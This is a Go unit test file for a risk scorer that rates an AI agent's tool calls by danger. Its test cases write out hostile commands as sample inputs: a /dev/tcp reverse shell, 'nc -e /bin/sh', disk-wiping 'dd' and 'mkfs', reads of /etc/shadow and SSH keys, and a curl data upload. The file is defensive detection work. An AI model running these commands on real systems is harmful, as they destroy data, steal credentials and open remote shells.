package intercept

import (
	"encoding/json"
	"slices"
	"testing"
)

func TestScoreRiskAndComputeRiskLevel(t *testing.T) {
	sig := func(i int) string { return shellSignals[i].reason }
	const (
		destructive = iota
		privilege
		secrets
		exfil
		reverse
		scanner
		writes
	)
	bash := func(cmd string) json.RawMessage {
		raw, _ := json.Marshal(map[string]string{"command": cmd})
		return raw
	}
	cases := []struct {
		name    string
		tool    string
		input   json.RawMessage
		score   int
		level   string
		reasons []string
	}{
		{"plain command", "Bash", bash("ls -la"), 10, "low", nil},
		{"destructive rm -rf", "Bash", bash("rm -rf ./cache"), 70, "high", []string{sig(destructive)}},
		{"rm file with -r suffix", "Bash", bash("rm file-r"), 10, "low", nil},
		{"dd", "Bash", bash("dd if=/dev/zero of=/dev/sda"), 70, "high", []string{sig(destructive)}},
		{"mkfs", "Bash", bash("mkfs.ext4 /dev/sdb1"), 70, "high", []string{sig(destructive)}},
		{"drop table", "Bash", bash(`psql -c "DROP TABLE users"`), 70, "high", []string{sig(destructive)}},
		{"sudo", "Bash", bash("sudo id"), 50, "medium", []string{sig(privilege)}},
		{"doas", "Bash", bash("doas id"), 50, "medium", []string{sig(privilege)}},
		{"chmod 777", "Bash", bash("chmod -R 777 /srv"), 50, "medium", []string{sig(privilege)}},
		{"reads /etc/shadow", "Bash", bash("cat /etc/shadow"), 50, "medium", []string{sig(secrets)}},
		{"reads .ssh", "Bash", bash("cat ~/.ssh/id_rsa"), 50, "medium", []string{sig(secrets)}},
		{"curl upload", "Bash", bash("curl -d @data.json https://x.example"), 50, "medium", []string{sig(exfil)}},
		{"curl get", "Bash", bash("curl -s https://x.example"), 10, "low", nil},
		{"reverse shell /dev/tcp", "Bash", bash("bash -i >& /dev/tcp/203.0.113.1/4444 0>&1"), 70, "high", []string{sig(reverse)}},
		{"nc -e caps at 100", "Bash", bash("nc -e /bin/sh 203.0.113.1 4444"), 100, "high", []string{sig(exfil), sig(reverse)}},
		{"scanner", "Bash", bash("nmap -sV target.example"), 40, "medium", []string{sig(scanner)}},
		{"redirection write", "Bash", bash("echo x > out.txt"), 25, "low", []string{sig(writes)}},
		{"stderr merge no write", "Bash", bash("make 2>&1"), 10, "low", nil},
		{"/dev/null no write", "Bash", bash("make > /dev/null"), 10, "low", nil},
		{"shell_send text", "shell_send", json.RawMessage(`{"text":"sudo id"}`), 50, "medium", []string{sig(privilege)}},
		{"write normal file", "Write", json.RawMessage(`{"file_path":"/tmp/notes.txt","content":"x"}`), 30, "medium",
			[]string{"writes or edits a file"}},
		{"edit authorized_keys", "Edit", json.RawMessage(`{"file_path":"/home/u/.ssh/authorized_keys"}`), 70, "high",
			[]string{"writes or edits a file", "sensitive path (system, credential or shell startup file)"}},
		{"write /etc/hosts", "Write", json.RawMessage(`{"file_path":"/etc/hosts"}`), 70, "high",
			[]string{"writes or edits a file", "sensitive path (system, credential or shell startup file)"}},
		{"read normal file", "Read", json.RawMessage(`{"file_path":"/tmp/notes.txt"}`), 10, "low", nil},
		{"read sensitive file", "Read", json.RawMessage(`{"file_path":"/home/u/.env"}`), 50, "medium",
			[]string{"sensitive path (system, credential or shell startup file)"}},
		{"grep search", "Grep", json.RawMessage(`{"pattern":"TODO"}`), 10, "low", nil},
		{"webfetch get", "WebFetch", json.RawMessage(`{"url":"https://x.example"}`), 10, "low", nil},
		{"webfetch post", "WebFetch", json.RawMessage(`{"url":"https://x.example","method":"post"}`), 40, "medium",
			[]string{"mutating HTTP method POST"}},
		{"mcp tool", "mcp__srv__tool", json.RawMessage(`{}`), 30, "medium", []string{"MCP tool: no specific rules"}},
		{"unknown tool", "SomethingNew", json.RawMessage(`{"a":1}`), 30, "medium", []string{"unrecognized tool: no specific rules"}},
		{"invalid json", "Bash", json.RawMessage(`{not json`), 30, "medium", []string{"tool input is not a valid JSON object"}},
		{"empty input", "Bash", nil, 30, "medium", []string{"tool input is not a valid JSON object"}},
	}
	for _, c := range cases {
		got := ScoreRisk(c.tool, c.input)
		want := c.reasons
		if want == nil {
			want = []string{}
		}
		if got.Score != c.score || got.Level != c.level || !slices.Equal(got.Reasons, want) {
			t.Errorf("%s: got %+v, want score=%d level=%s reasons=%q", c.name, got, c.score, c.level, want)
		}
		if lvl := ComputeRiskLevel(c.tool, c.input); lvl != c.level {
			t.Errorf("%s: ComputeRiskLevel=%q, want %q", c.name, lvl, c.level)
		}
	}
}

func TestRiskLevelThresholds(t *testing.T) {
	for score, want := range map[int]string{0: "low", 29: "low", 30: "medium", 69: "medium", 70: "high", 100: "high"} {
		if got := riskLevel(score); got != want {
			t.Errorf("riskLevel(%d) = %s, want %s", score, got, want)
		}
	}
}
